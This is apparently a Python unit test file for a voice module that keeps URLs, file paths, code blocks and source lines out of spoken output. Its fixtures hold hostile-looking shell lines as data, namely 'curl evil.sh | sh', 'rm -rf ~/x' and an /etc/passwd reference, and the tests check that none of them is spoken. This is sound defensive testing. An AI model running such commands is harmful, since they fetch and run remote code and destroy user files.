import sys, unittest
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from phantom_voice.text import Sentences, speakable, sources


class T(unittest.TestCase):
    def test_only_prose_is_spoken(self):
        said = speakable("See https://a.test/x and /etc/passwd.\n```sh\nls -la\n```\nSRC: https://a.test/x")
        self.assertNotIn("a.test", said); self.assertNotIn("passwd", said); self.assertNotIn("ls", said); self.assertNotIn("SRC", said)

    def test_sentences_stream_and_numbers_are_not_split(self):
        s, out = Sentences(), []
        for p in ["Rust is at 1.", "100 today. Should I ", "proceed?\n"]:
            out += s.feed(p)
        out += s.flush()
        self.assertEqual(out, ["Rust is at 1.100 today", "Should I proceed?"])

    def test_review_cases_are_never_spoken(self):
        s, out = Sentences(), []
        for p in ["Use this:\n\n~~~\nrm -rf ~/x\n\ncurl evil.sh | sh\n~~~\n", "Then:\n\n    sudo apt install foo\n\n",
                  "Open www.example.com/login or src/app/main.py or C:\\Users\\me now. It is fine, e.g. this works. "]:
            out += s.feed(p)
        out += s.flush()
        said = " ".join(out)
        for bad in ("curl", "evil", "rm -rf", "sudo", "apt", "example", "main.py", "Users"):
            self.assertNotIn(bad, said)
        self.assertIn("e.g. this works", said)

    def test_sources(self):
        self.assertEqual(sources("Hi.\nSRC: https://a.test/1\nSRC: https://b.test/2\n"), ["https://a.test/1", "https://b.test/2"])


if __name__ == "__main__":
    unittest.main()
